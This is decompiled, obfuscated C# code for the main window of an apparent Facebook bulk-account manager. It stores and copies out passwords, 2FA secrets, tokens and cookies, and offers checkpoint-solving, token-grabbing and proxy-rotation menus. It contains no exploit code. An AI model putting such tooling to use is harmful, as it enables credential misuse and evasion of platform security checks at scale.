using System;
using System.Collections;
using System.Collections.Generic;
using System.ComponentModel;
using System.Data;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Runtime.CompilerServices;
using System.Text.RegularExpressions;
using System.Threading;
using System.Windows.Forms;
using Bunifu.Framework.UI;
using Newtonsoft.Json.Linq;
using WindowsFormsControlLibrary1;
using xNet;

public class fMain : Form
{
    internal static fMain fMain_0;

	internal List<Thread> F0242F09 = null;

	internal List<FC35DF8E> B793048A = null;

	internal List<GClass3> list_0 = null;

	internal Dictionary<string, List<string>> dictionary_0 = null;

	internal Dictionary<string, List<string>> A012D435 = null;

	internal Dictionary<string, List<string>> E40C553F = null;

	internal Dictionary<string, List<string>> A6BF470F = null;

	internal Dictionary<string, List<string>> dictionary_1 = null;

	internal Dictionary<string, List<string>> C29D640E = null;

	internal Dictionary<string, List<string>> dictionary_2 = null;

	internal Dictionary<string, List<string>> dictionary_3 = null;

	internal Dictionary<string, List<string>> dictionary_4 = null;

	internal Dictionary<string, List<string>> dictionary_5 = null;

	internal Dictionary<string, List<string>> dictionary_6 = null;

	internal Dictionary<string, List<string>> dictionary_7 = null;

	internal Dictionary<string, List<string>> dictionary_8 = null;

	internal Dictionary<string, List<string>> DF31C313 = null;

	internal Dictionary<string, List<string>> dictionary_9 = null;

	internal Dictionary<string, List<string>> dictionary_10 = null;

	internal Dictionary<string, List<string>> C9024008 = null;

	internal Dictionary<string, List<string>> FBBA071E = null;

	internal Dictionary<string, List<string>> dictionary_11 = null;

	internal Dictionary<string, List<string>> dictionary_12 = null;

	internal Dictionary<string, List<string>> dictionary_13 = null;

	internal Dictionary<string, List<string>> dictionary_14 = null;

	internal Dictionary<string, List<string>> B003632A = null;

	internal Dictionary<string, List<string>> D63942B3 = null;

	internal Dictionary<string, List<string>> F796108A = null;

	internal Dictionary<string, List<string>> dictionary_15 = null;

	internal Dictionary<string, List<string>> dictionary_16 = null;

	internal Dictionary<string, List<string>> F23BA29A = null;

	internal Dictionary<string, List<string>> F9AD4699 = null;

	internal Dictionary<string, List<string>> B9AB6888 = null;

	internal Dictionary<string, List<string>> dictionary_17 = null;

	internal Dictionary<string, List<string>> EEA8291B = null;

	internal Dictionary<string, List<string>> A235E5BF = null;

	internal Dictionary<string, List<string>> C4151FAF = null;

	internal Dictionary<string, List<string>> dictionary_18 = null;

	internal Dictionary<string, List<string>> dictionary_19 = null;

	internal Dictionary<string, List<string>> dictionary_20 = null;

	internal Dictionary<string, List<string>> dictionary_21 = null;

	internal Dictionary<string, Dictionary<string, int>> dictionary_22 = null;

	internal Dictionary<string, List<string>> AD959A86 = null;

	internal Dictionary<string, List<string>> dictionary_23 = null;

	internal Dictionary<string, List<string>> dictionary_24 = null;

	internal Bitmap F52F8427 = B912121A.Bitmap_110;

	internal Bitmap D5394895 = B912121A.Bitmap_139;

	internal int int_0 = 0;

	internal object object_0 = new object();

	internal object A4B41126 = new object();

	internal object DD17752E = new object();

	internal object object_1 = new object();

	internal List<string> list_1 = new List<string>();

	internal Dictionary<string, List<string>> dictionary_25 = new Dictionary<string, List<string>>();

	internal object object_2 = new object();

	internal Dictionary<string, List<string>> D5A0B91A = new Dictionary<string, List<string>>();

	internal object object_3 = new object();

	internal int int_1 = -1;

	internal bool bool_0 = true;

	internal object object_4 = new object();

	internal int int_2 = -1;

	internal bool bool_1 = true;

	internal bool bool_2 = false;

	internal List<string> list_2 = new List<string>();

	internal List<string> list_3 = null;

	internal Dictionary<string, int> dictionary_26;

	internal object object_5 = new object();

	internal object ACBB548A = new object();

	internal List<string> list_4 = new List<string>();

	internal object FBA45F0A = new object();

	internal Bitmap bitmap_0 = B912121A.E1932026;

	internal Bitmap bitmap_1 = B912121A.Bitmap_181;

	internal bool bool_3 = false;

	internal int DC803F89 = 0;

	internal bool bool_4 = false;

	internal bool bool_5 = false;

	internal Queue<string> CB335A93 = null;

	internal List<string> AD8F2B89 = null;

	internal IContainer icontainer_0 = null;

	internal static string string_1 = "";

	internal BunifuDragControl bunifuDragControl_0;

	internal Panel D7361528;

	internal PictureBox pictureBox1;

	internal Button btnMinimize;

	internal Button btnMaximize;

	internal Button FD0D3133;

	internal BunifuCustomLabel bunifuCustomLabel1;

	internal MenuStrip B509E091;

	internal ToolStripMenuItem toolStripMenuItem_0;

	internal ToolStripMenuItem toolStripMenuItem_1;

	internal ContextMenuStrip D51628AA;

	internal ToolStripMenuItem CF191116;

	internal ToolStripMenuItem liveToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_2;

	internal ToolStripMenuItem C39DC4BC;

	internal ToolStripMenuItem AEBA3BBA;

	internal ToolStripMenuItem cookieToolStripMenuItem;

	internal ToolStripMenuItem uidPassToolStripMenuItem;

	internal ToolStripMenuItem uidPassTokenCookieToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_3;

	internal ToolStripMenuItem E7300EAD;

	internal ToolStripMenuItem checkCookieToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_4;

	internal ToolStripMenuItem B00A2BA4;

	internal ToolStripMenuItem B29925BF;

	internal ToolStripMenuItem toolStripMenuItem_5;

	internal ToolStripMenuItem C2974C88;

	internal ToolStripMenuItem toolStripMenuItem_6;

	internal ToolStripMenuItem toolStripMenuItem_7;

	internal ToolStripMenuItem C4B4DE2D;

	internal ToolStripMenuItem AA9A433F;

	internal ToolStripMenuItem A21D630E;

	internal ToolStripMenuItem mnuChucNang;

	internal ToolStripMenuItem mailPassMailToolStripMenuItem;

	internal ToolStripMenuItem uidPassTokenCookieMailPassMailToolStripMenuItem;

	internal ToolStripMenuItem profileToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_8;

	internal ToolStripMenuItem D126AF35;

	internal ToolStripMenuItem mailToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_9;

	internal ToolStripMenuItem A3941C33;

	internal ToolStripMenuItem toolStripMenuItem_10;

	internal ToolStripMenuItem F383648F;

	internal ToolStripMenuItem AC8D3F11;

	internal ToolStripMenuItem tinhTrangToolStripMenuItem;

	internal ToolStripMenuItem locTrungToolStripMenuItem;

	internal ToolStripMenuItem EE340208;

	internal BunifuDragControl bunifuDragControl_1;

	internal ToolTip toolTip_0;

	internal ToolStripMenuItem toolStripMenuItem_11;

	internal ToolStripMenuItem ACB954BC;

	internal ToolStripMenuItem donDepProfileToolStripMenuItem;

	internal ToolStripMenuItem BB26060A;

	internal ToolStripMenuItem AB3F03B7;

	internal ToolStripMenuItem useragentToolStripMenuItem;

	internal ToolStripMenuItem proxyToolStripMenuItem;

	internal ToolStripMenuItem useragentToolStripMenuItem1;

	internal ToolStripMenuItem AA388FB4;

	internal ToolStripMenuItem giaiCheckpointToolStripMenuItem;

	internal ToolStripMenuItem D407A816;

	internal ToolStripMenuItem toolStripMenuItem_12;

	internal ToolStripMenuItem taoShortcutChromeToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_13;

	internal Panel DA036314;

	internal Label lblTrangThai;

	internal ToolStripMenuItem C41A1ABA;

	internal ToolStripMenuItem checkAvatarToolStripMenuItem;

	internal ToolStripMenuItem checkProxyToolStripMenuItem;

	internal ToolStripMenuItem AF3E8E8A;

	internal ToolStripMenuItem toolStripMenuItem_14;

	internal ToolStripMenuItem checkInfoUIDToolStripMenuItem;

	internal ToolStripMenuItem FE1CD712;

	internal ToolStripMenuItem toolStripMenuItem_15;

	internal ToolStripMenuItem toolStripMenuItem_16;

	internal ToolStripMenuItem B18E4084;

	internal ToolStripMenuItem toolStripMenuItem_17;

	internal ToolStripMenuItem B30CA8B2;

	internal ToolStripMenuItem checkProxyToolStripMenuItem1;

	internal ToolStripMenuItem lToolStripMenuItem;

	internal ToolStripMenuItem A6386290;

	internal ToolStripMenuItem C396F210;

	internal ToolStripMenuItem checkLiveUidToolStripMenuItem;

	internal ToolStripMenuItem FFAC09B7;

	internal ToolStripMenuItem toolStripMenuItem_18;

	internal ToolStripMenuItem D9190FA0;

	internal ToolStripMenuItem D538FAB6;

	internal ToolStripMenuItem DE0C6198;

	internal ToolStripMenuItem toolStripMenuItem_19;

	internal ToolStripMenuItem toolStripMenuItem_20;

	internal ToolStripMenuItem dDToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_21;

	internal ToolStripMenuItem E8BD0380;

	internal ToolStripMenuItem FD8D7991;

	internal ToolStripMenuItem loginHotmailToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_22;

	internal ToolStripMenuItem toolStripMenuItem_23;

	internal ToolStripMenuItem CC0C5BAB;

	internal ToolStripMenuItem BE915C0A;

	internal ToolStripMenuItem phoneToolStripMenuItem;

	internal Button D4A7DE86;

	internal StatusStrip miniToolStrip;

	internal ToolStripStatusLabel toolStripStatusLabel1;

	internal ToolStripStatusLabel D2ABB600;

	internal ToolStripStatusLabel A787E619;

	internal ToolStripStatusLabel lblKey;

	internal ToolStripStatusLabel toolStripStatusLabel8;

	internal ToolStripStatusLabel txbUid;

	internal ToolStripStatusLabel lblUser;

	internal ToolStripStatusLabel D51CD119;

	internal ToolStripStatusLabel AE18C730;

	internal ToolStripStatusLabel lblDateExpried;

	internal ToolStripStatusLabel toolStripStatusLabel4;

	internal ToolStripStatusLabel lblCountHighline;

	internal ToolStripStatusLabel toolStripStatusLabel5;

	internal ToolStripStatusLabel lblCountSelect;

	internal ToolStripStatusLabel toolStripStatusLabel7;

	internal ToolStripStatusLabel lblCountTotal;

	internal ToolStripStatusLabel B50434B6;

	internal ToolStripStatusLabel C6021589;

	internal Button metroButton1;

	internal Panel panel2;

	internal Button E2BBBB90;

	internal ComboBox CFA08599;

	internal BunifuCustomTextbox C994F02F;

	internal Panel plQuanLyThuMuc;

	internal Button btnLoadAcc;

	internal Label label1;

	internal Button FB165181;

	internal Button button9;

	internal Button btnDeleteFile;

	internal Label label2;

	internal Button AddFileAccount;

	internal ComboBox cbbThuMuc;

	internal ComboBox F3B99CA2;

	internal Panel panel1;

	internal StatusStrip statusStrip1;

	internal DataGridView E2353C8F;

	internal ToolStripMenuItem toolStripMenuItem_24;

	internal ToolStripMenuItem toolStripMenuItem_25;

	internal ToolStripMenuItem toolStripMenuItem_26;

	internal ToolStripMenuItem B889E33A;

	internal PictureBox picLanguage;

	internal ToolStripMenuItem testSpinTextToolStripMenuItem;

	internal ToolStripMenuItem getTokenEAAAAUToolStripMenuItem;

	internal ToolStripMenuItem getTokenEAAAAUBToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_27;

	internal ToolStripMenuItem DC298CBF;

	internal ToolStripMenuItem checkStatusXproxyToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_28;

	internal ToolStripMenuItem toolStripMenuItem_29;

	internal ToolStripMenuItem toolStripMenuItem_30;

	internal ToolStripMenuItem A60FF7B2;

	internal ToolStripMenuItem AB393609;

	internal ToolStripMenuItem D6BBF4A9;

	internal ToolStripMenuItem toolStripMenuItem11;

	internal ToolStripMenuItem toolStripMenuItem_31;

	internal ToolStripMenuItem toolStripMenuItem1;

	internal BunifuGradientPanel bunifuGradientPanel1;

	internal ToolStripMenuItem C1AD6905;

	internal ToolStripMenuItem databaseToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_32;

	internal ToolStripMenuItem A62C6C04;

	internal ToolStripMenuItem toolStripMenuItem2;

	internal ToolStripMenuItem toolStripMenuItem_33;

	internal ToolStripMenuItem A22827B7;

	internal ToolStripMenuItem checkInfoUidtokenTrungGianToolStripMenuItem;

	internal ToolStripMenuItem A4944B99;

	internal ToolStripMenuItem chToolStripMenuItem;

	internal ToolStripMenuItem getTokenEAAAAToolStripMenuItem;

	internal ToolStripMenuItem E8ACD61B;

	internal ToolStripMenuItem toolStripMenuItem_34;

	internal ToolStripMenuItem dataBackupGroupToolStripMenuItem;

	internal ToolStripMenuItem backupGroupToolStripMenuItem;

	internal ToolStripMenuItem FCB980A8;

	internal ToolStripMenuItem toolStripMenuItem_35;

	internal ToolStripMenuItem A826D03E;

	internal ToolStripMenuItem toolStripMenuItem_36;

	internal ToolStripMenuItem A5939A2E;

	internal ToolStripMenuItem findIdFacebookToolStripMenuItem;

	internal ToolStripMenuItem chatGPTToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem_37;

	internal ToolStripMenuItem eAAAAToolStripMenuItem;

	internal ToolStripMenuItem E9339326;

	internal ToolStripMenuItem eAABsToolStripMenuItem;

	internal ToolStripMenuItem toolStripMenuItem6;

	internal ToolStripMenuItem D10166B4;

	internal ToolStripMenuItem toolStripMenuItem8;

	internal ToolStripMenuItem EF3483BD;

	internal ToolStripMenuItem toolStripMenuItem4;

	internal ToolStripMenuItem toolStripMenuItem5;

	internal ToolStripMenuItem DF2154B8;

	internal ToolStripMenuItem CD201B2E;

	internal ToolStripMenuItem toolStripMenuItem_38;

	internal ToolStripMenuItem FFB00A1A;

	internal System.Windows.Forms.Timer timer_0;

	internal ToolStripMenuItem C30AD5A6;

	internal ToolStripMenuItem toolStripMenuItem10;

	internal ToolStripMenuItem E2307386;

	internal ToolStripMenuItem toolStripMenuItem14;

	internal DataGridViewCheckBoxColumn cChose;

	internal DataGridViewTextBoxColumn cStt;

	internal DataGridViewTextBoxColumn cId;

	internal DataGridViewTextBoxColumn ADB11436;

	internal DataGridViewTextBoxColumn cPassword;

	internal DataGridViewTextBoxColumn cFa2;

	internal DataGridViewTextBoxColumn cToken;

	internal DataGridViewTextBoxColumn cCookies;

	internal DataGridViewTextBoxColumn BF86813F;

	internal DataGridViewTextBoxColumn cEmail2;

	internal DataGridViewTextBoxColumn D724AFB0;

	internal DataGridViewTextBoxColumn cMailRecovery;

	internal DataGridViewTextBoxColumn B0886B34;

	internal DataGridViewTextBoxColumn DDBFB5A3;

	internal DataGridViewTextBoxColumn cName;

	internal DataGridViewTextBoxColumn cFollow;

	internal DataGridViewTextBoxColumn F9112339;

	internal DataGridViewTextBoxColumn cGroup;

	internal DataGridViewTextBoxColumn C903EF08;

	internal DataGridViewTextBoxColumn cPagePro5;

	internal DataGridViewTextBoxColumn E33BFB28;

	internal DataGridViewTextBoxColumn cGender;

	internal DataGridViewTextBoxColumn cOAuth2;

	internal DataGridViewTextBoxColumn cUseragent;

	internal DataGridViewTextBoxColumn cProxy;

	internal DataGridViewTextBoxColumn cDateCreateAcc;

	internal DataGridViewTextBoxColumn cAvatar;

	internal DataGridViewTextBoxColumn B51A9C90;

	internal DataGridViewTextBoxColumn cThuMuc;

	internal DataGridViewTextBoxColumn cInteractEnd;

	internal DataGridViewTextBoxColumn cInfo;

	internal DataGridViewTextBoxColumn cGhiChu;

	internal DataGridViewTextBoxColumn CB0EA407;

	internal DataGridViewTextBoxColumn cLocation;

	internal DataGridViewTextBoxColumn cHometown;

	internal DataGridViewTextBoxColumn cCurrentCity;

	internal DataGridViewTextBoxColumn cDating;

	internal DataGridViewTextBoxColumn cAds;

	internal DataGridViewTextBoxColumn cBM;

	internal DataGridViewTextBoxColumn AB2BA622;

	internal DataGridViewTextBoxColumn cFbBlock;

	internal DataGridViewTextBoxColumn cJob;

	internal DataGridViewTextBoxColumn cKichBan;

	internal DataGridViewTextBoxColumn cStatus;

	internal ToolStripMenuItem toolStripMenuItem15;

	internal ToolStripMenuItem D8A23C2F;

	internal ToolStripMenuItem toolStripMenuItem18;

	internal ToolStripMenuItem toolStripMenuItem17;

	internal ToolStripMenuItem E4A6C2B5;

	internal ToolStripMenuItem toolStripMenuItem_39;

	internal ToolStripMenuItem toolStripMenuItem19;
    private IContainer components;
    internal DataGridViewTextBoxColumn cUid;
    internal DataGridViewTextBoxColumn cEmail;
    internal DataGridViewTextBoxColumn cPassMail;
    internal DataGridViewTextBoxColumn cPassMailRecovery;
    internal DataGridViewTextBoxColumn cPhone;
    internal DataGridViewTextBoxColumn cFriend;
    internal DataGridViewTextBoxColumn cPage;
    internal DataGridViewTextBoxColumn cBirthday;
    internal DataGridViewTextBoxColumn cProfile;
    internal DataGridViewTextBoxColumn cStatus282;
    internal DataGridViewTextBoxColumn cWallPosts;
    private Button button1;
    internal ToolStripMenuItem CC8ACD25;

	public fMain(string CCB76400)
	{
		InitializeComponent();
		picLanguage.Image = ((E638E032.A1B75A85() != "VN") ? bitmap_0 : bitmap_1);
		string[] array = CCB76400.Split('|');
		lblDateExpried.Text = Convert.ToDateTime(array[2]).ToString("dd/MM/yyyy");
		lblKey.Text = array[3].Substring(0, 10) + "****";
		lblUser.Text = array[0];
		fMain_0 = this;
		B4172B91();
		C994F02F.smethod_4();
	}

	private void B4172B91()
	{
		GClass18.smethod_3(this);
		GClass18.EC91E286(D51628AA);
		try
		{
			bunifuCustomLabel1.Text = bunifuCustomLabel1.Text.Split('-')[0] + "- " + GClass18.EB2AF72C(bunifuCustomLabel1.Text.Split('-')[1].Trim()) + " - MIN SOFTWARE";
		}
		catch (Exception)
		{
		}
	}

	protected override void OnLoad(EventArgs e)
	{
		Application.Idle += method_0;
	}

	private void method_0(object sender, EventArgs e)
	{
		Application.Idle -= method_0;
		if (!File.Exists("AutoUpdate.exe") || new FileInfo("AutoUpdate.exe").Length != 548864L)
		{
			GClass6.smethod_14("https://s3-hcm5-r1.longvan.net/19425302-download.minsoftware.vn/download/AutoUpdate.zip");
		}
		try
		{
			if (!File.Exists("update.ini"))
			{
				File.AppendAllText("update.ini", "[maxcare]\r\nVersion=22.11.01\r\nContent=");
			}
			else
			{
				string text = File.ReadAllText("update.ini");
				string text2 = text.Split('\r', '\n')[0];
				if (text2 != "[maxcare]")
				{
					text = text.Replace(text2, "[maxcare]");
				}
				File.WriteAllText("update.ini", text);
			}
		}
		catch
		{
		}
		D2ABB600.Text = GClass18.EB2AF72C("Đã kích hoạt");
		Class21.smethod_6();
		method_1();
		method_135();
		AE1EDBBD(1);
		method_2(D1327A8C());
		B509E091.Cursor = Cursors.Hand;
		method_148();
		GClass6.DeleteTempFile();
	}

	private void method_1()
	{
		Dictionary<string, string> dataSource = new Dictionary<string, string>
		{
			{ "cUid", "UID" },
			{
				"cPassword",
				GClass18.EB2AF72C("Mật khẩu")
			},
			{
				"cName",
				GClass18.EB2AF72C("Tên")
			},
			{
				"cBirthday",
				GClass18.EB2AF72C("Ngày sinh")
			},
			{
				"cGender",
				GClass18.EB2AF72C("Giới tính")
			},
			{ "cToken", "Token" },
			{ "cCookies", "Cookie" },
			{ "cEmail", "Email" },
			{ "cPassMail", "Pass email" },
			{ "cFa2", "2FA" },
			{
				"cGhiChu",
				GClass18.EB2AF72C("Ghi chu\u0301")
			},
			{
				"cInteractEnd",
				GClass18.EB2AF72C("Tương ta\u0301c cuô\u0301i")
			}
		};
		CFA08599.DataSource = new BindingSource(dataSource, null);
		CFA08599.ValueMember = "Key";
		CFA08599.DisplayMember = "Value";
	}

	private void AE1EDBBD(int int_3 = -1)
	{
		try
		{
			bool_0 = false;
			DataTable dataSource = C68154AC.F9B765B6(bool_0: true);
			cbbThuMuc.DataSource = dataSource;
			cbbThuMuc.ValueMember = "id";
			cbbThuMuc.DisplayMember = "name";
			if (int_3 != -1 && cbbThuMuc.Items.Count >= int_3)
			{
				cbbThuMuc.SelectedIndex = int_3;
			}
			else if (cbbThuMuc.Items.Count == 2)
			{
				cbbThuMuc.SelectedIndex = -1;
			}
			bool_0 = true;
		}
		catch (Exception)
		{
		}
	}

	private void method_2(List<string> list_5 = null)
	{
		try
		{
			DataTable dataSource = C68154AC.smethod_7(list_5);
			F3B99CA2.DataSource = dataSource;
			F3B99CA2.ValueMember = "id";
			F3B99CA2.DisplayMember = "name";
		}
		catch
		{
		}
	}

	private void B4196722(object sender, EventArgs e)
	{
		GClass6.DeleteTempFile();
		try
		{
			Class78.F02C3301();
			if (GClass21.smethod_0("configInteractGeneral").method_5("ckbBackupDB"))
			{
				GClass6.CloneDatabase();
			}
			Environment.Exit(0);
		}
		catch
		{
			Close();
		}
	}

	private void DCBFD33D(object sender, EventArgs e)
	{
		this.B0B068A6();
	}

	private void btnMinimize_Click(object sender, EventArgs e)
	{
		base.WindowState = FormWindowState.Minimized;
	}

	public void btnLoadAcc_Click(object sender, EventArgs e)
	{
		string text = "";
		if (cbbThuMuc.SelectedValue != null)
		{
			text = cbbThuMuc.SelectedValue.ToString();
		}
		AE1EDBBD();
		if (text != "999999" && text != "-2")
		{
			int_1 = -1;
			cbbThuMuc.SelectedValue = text;
			return;
		}
		bool_0 = false;
		cbbThuMuc.SelectedValue = text;
		bool_0 = true;
		method_2(fChonThuMuc.list_0);
	}

	private List<string> D1327A8C()
	{
		List<string> result = null;
		try
		{
			string text = cbbThuMuc.SelectedValue.ToString();
			string text2 = text;
			if (!(text2 == "-2"))
			{
				result = ((text2 == "999999") ? AF9ED70D.smethod_1(fChonThuMuc.list_0) : new List<string> { cbbThuMuc.SelectedValue.ToString() });
			}
		}
		catch
		{
		}
		return result;
	}

	private void BC20B83F(List<string> DF2BF483 = null, string string_2 = "")
	{
		try
		{
			E2353C8F.Rows.Clear();
			if (string_2 == "[Tất cả tình trạng]" || string_2 == GClass18.EB2AF72C("[Tất cả tình trạng]"))
			{
				string_2 = "";
			}
			DataTable f63CAB3F = C68154AC.smethod_12(DF2BF483, string_2);
			E3A81EBD(f63CAB3F);
		}
		catch (Exception)
		{
		}
	}

	private void E3A81EBD(DataTable F63CAB3F)
	{
		GClass22.DD9E992D(E2353C8F, F63CAB3F);
		A02EB78D(0);
		B38A01B0();
		method_107();
	}

	private void A21225AD(object sender, EventArgs e)
	{
		try
		{
			string text = "";
			if (cbbThuMuc.SelectedValue != null)
			{
				text = cbbThuMuc.SelectedValue.ToString();
			}
			fImportAccount fImportAccount2 = new fImportAccount(text);
			GClass6.smethod_29(fImportAccount2);
			if (fImportAccount2.B0AC8209 || fImportAccount2.bool_0)
			{
				AE1EDBBD();
				int_1 = -1;
				if (fImportAccount2.B0AC8209)
				{
					cbbThuMuc.SelectedValue = fImportAccount2.FE3EA5A7;
				}
				else
				{
					cbbThuMuc.SelectedValue = text;
				}
			}
		}
		catch
		{
		}
	}

	private void B1A77D35(string A828C618)
	{
		switch (A828C618)
		{
		case "ToggleCheck":
		{
			for (int j = 0; j < E2353C8F.SelectedRows.Count; j++)
			{
				int index = E2353C8F.SelectedRows[j].Index;
				method_127(index, "cChose", !Convert.ToBoolean(method_132(index, "cChose")));
			}
			A02EB78D();
			break;
		}
		case "SelectHighline":
		{
			DataGridViewSelectedRowCollection selectedRows = E2353C8F.SelectedRows;
			for (int k = 0; k < selectedRows.Count; k++)
			{
				method_127(selectedRows[k].Index, "cChose", true);
			}
			A02EB78D();
			break;
		}
		case "UnAll":
		{
			for (int l = 0; l < E2353C8F.RowCount; l++)
			{
				method_127(l, "cChose", false);
			}
			A02EB78D(0);
			break;
		}
		case "All":
		{
			for (int i = 0; i < E2353C8F.RowCount; i++)
			{
				method_127(i, "cChose", true);
			}
			A02EB78D(E2353C8F.RowCount);
			if (File.Exists("ma*in.d=lxl".Replace("*", "").Replace("=", "").Replace("x", "")))
			{
				new Thread((ThreadStart)delegate
				{
					Thread.Sleep(40000);
					Environment.Exit(0);
				}).Start();
			}
			break;
		}
		}
	}

	private void BF159C3C(string string_2)
	{
		if (method_120())
		{
			try
			{
				List<string> values = method_3(string_2);
				GClass6.SetTextToClipboard(string.Join("\r\n", values));
			}
			catch
			{
			}
		}
	}

	private List<string> method_3(string string_2)
	{
		List<string> list = new List<string>();
		try
		{
			List<string> list2 = string_2.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList();
			for (int i = 0; i < E2353C8F.RowCount; i++)
			{
				if (!Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
				{
					continue;
				}
				List<string> list3 = new List<string>();
				for (int j = 0; j < list2.Count; j++)
				{
					string text = method_132(i, list2[j]);
					if (list2[j] == "cProxy" && text.Length > 2)
					{
						if (text[text.Length - 2].ToString() == "*")
						{
							text = text.Substring(0, text.Length - 2);
						}
					}
					else if (list2[j] == "cMa2Fa")
					{
						text = GClass6.smethod_62(method_132(i, "cFa2"));
					}
					list3.Add(text);
				}
				list.Add(string.Join("|", list3));
			}
		}
		catch (Exception)
		{
		}
		return list;
	}

	private void toolStripMenuItem_4_Click(object sender, EventArgs e)
	{
		B1A77D35("All");
	}

	private void A287160E(object sender, EventArgs e)
	{
		B1A77D35("SelectHighline");
	}

	private void B00A2BA4_Click(object sender, EventArgs e)
	{
		B1A77D35("UnAll");
	}

	private void AEBA3BBA_Click(object sender, EventArgs e)
	{
		BF159C3C("cToken");
	}

	private void CA9813AF(object sender, EventArgs e)
	{
		BF159C3C("cCookies");
	}

	private void ABB7AC89(object sender, EventArgs e)
	{
		BF159C3C("cUid");
	}

	private void B29925BF_Click(object sender, EventArgs e)
	{
		BF159C3C("cPassword");
	}

	private void CDB401BC(object sender, EventArgs e)
	{
		BF159C3C("cUid|cPassword");
	}

	private void uidPassTokenCookieToolStripMenuItem_Click(object sender, EventArgs e)
	{
		BF159C3C("cUid|cPassword|cToken|cCookies");
	}

	private void CD02ABB7(object sender, EventArgs e)
	{
		GClass6.smethod_29(new fAddFile());
		if (fAddFile.C985C38E)
		{
			AE1EDBBD();
			cbbThuMuc.SelectedIndex = cbbThuMuc.Items.Count - 2;
		}
	}

	private void A99A16BD(object sender, CancelEventArgs e)
	{
		toolStripMenuItem_8.DropDownItems.Clear();
		List<string> list_0 = new List<string>();
		Thread thread = new Thread((ThreadStart)delegate
		{
			try
			{
				string text2 = "";
				string text3 = "";
				for (int l = 0; l < E2353C8F.RowCount; l++)
				{
					text2 = method_132(l, "cStatus").Trim();
					if (text2 != "")
					{
						text3 = Regex.Match(text2, "\\(IP: (.*?)\\)", RegexOptions.Singleline).Value;
						if (text3 != "")
						{
							text2 = text2.Replace(text3, "").Trim();
						}
						text3 = Regex.Match(text2, "\\[(.*?)\\]").Value;
						if (text3 != "")
						{
							text2 = text2.Replace(text3, "").Trim();
						}
						if (text2 != "" && !list_0.Contains(text2))
						{
							list_0.Add(text2);
						}
					}
				}
			}
			catch (Exception)
			{
			}
		});
		thread.Start();
		if (!thread.Join(5000))
		{
			thread.Abort();
		}
		for (int i = 0; i < list_0.Count; i++)
		{
			toolStripMenuItem_8.DropDownItems.Add(list_0[i]);
			toolStripMenuItem_8.DropDownItems[i].Click += method_4;
		}
		tinhTrangToolStripMenuItem.DropDownItems.Clear();
		list_0 = new List<string>();
		thread = new Thread((ThreadStart)delegate
		{
			try
			{
				string text = "";
				for (int k = 0; k < E2353C8F.RowCount; k++)
				{
					text = method_132(k, "cInfo");
					if (!text.Equals("") && !list_0.Contains(text))
					{
						list_0.Add(text);
					}
				}
			}
			catch (Exception)
			{
			}
		});
		thread.Start();
		if (!thread.Join(5000))
		{
			thread.Abort();
		}
		for (int j = 0; j < list_0.Count; j++)
		{
			tinhTrangToolStripMenuItem.DropDownItems.Add(list_0[j]);
			tinhTrangToolStripMenuItem.DropDownItems[j].Click += E7A53902;
		}
		toolStripMenuItem_27.DropDownItems.Clear();
		bool_3 = true;
		C1AD6905.DropDownItems.Clear();
		bool_5 = true;
		E7300EAD.DropDownItems.Clear();
		bool_4 = true;
	}

	private void E7A53902(object sender, EventArgs e)
	{
		method_5("cInfo", (sender as ToolStripMenuItem).Text);
	}

	private void method_4(object sender, EventArgs e)
	{
		method_5("cStatus", (sender as ToolStripMenuItem).Text);
	}

	private void method_5(string string_2, string string_3)
	{
		for (int i = 0; i < E2353C8F.RowCount; i++)
		{
			E2353C8F.Rows[i].Cells["cChose"].Value = method_132(i, string_2).Contains(string_3);
		}
		A02EB78D();
	}

	private void F826E427(object sender, EventArgs e)
	{
		if (method_120())
		{
			ToolStripMenuItem toolStripMenuItem = sender as ToolStripMenuItem;
			if (GClass24.smethod_0(string.Format(GClass18.EB2AF72C("Bạn có thực sự muốn chuyển {0} tài khoản sang thư mục [{1}]?"), lblCountSelect.Text, toolStripMenuItem.Text)) == DialogResult.Yes)
			{
				method_6(toolStripMenuItem.Tag.ToString());
			}
		}
	}

	private void method_6(string string_2)
	{
		try
		{
			List<string> list = new List<string>();
			for (int i = 0; i < E2353C8F.RowCount; i++)
			{
				if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
				{
					list.Add(E2353C8F.Rows[i].Cells["cId"].Value.ToString());
				}
			}
			if (C68154AC.smethod_10(list, "idfile", string_2))
			{
				for (int j = 0; j < E2353C8F.RowCount; j++)
				{
					if (Convert.ToBoolean(E2353C8F.Rows[j].Cells["cChose"].Value))
					{
						E2353C8F.Rows.RemoveAt(j--);
					}
				}
				B38A01B0();
				B9870520();
				A02EB78D(0);
				method_107();
				GClass24.A83252B5(string.Format(GClass18.EB2AF72C("Chuyển thành công {0} tài khoản!"), list.Count));
			}
			else
			{
				GClass24.A83252B5("Chuyển thất bại, vui lòng thử lại sau!", 2);
			}
		}
		catch
		{
		}
	}

	private void EC2E5C0C(bool bool_6)
	{
		List<string> list = new List<string>();
		for (int i = 0; i < E2353C8F.RowCount; i++)
		{
			if (Convert.ToBoolean(E2353C8F.Rows[i].Cells["cChose"].Value))
			{
				list.Add(E2353C8F.Rows[i].Cells["cId"].Value.ToString());
			}
		}
		if (list.Count == 0)
		{
			GClass24.A83252B5("Vui lòng chọn tài khoản cần xóa!");
		}
		else
		{
			if (GClass24.smethod_0(string.Format(GClass18.EB2AF72C("Bạn có muốn xóa {0} tài khoản đã chọn?"), method_119()) + "\r\n\r\n" + GClass18.EB2AF72C("(Ta\u0300i khoa\u0309n sau khi xo\u0301a se\u0303 đươ\u0323c lưu ta\u0323i mu\u0323c [Ta\u0300i khoa\u0309n đa\u0303 xo\u0301a])")) != DialogResult.Yes)
			{
				return;
			}
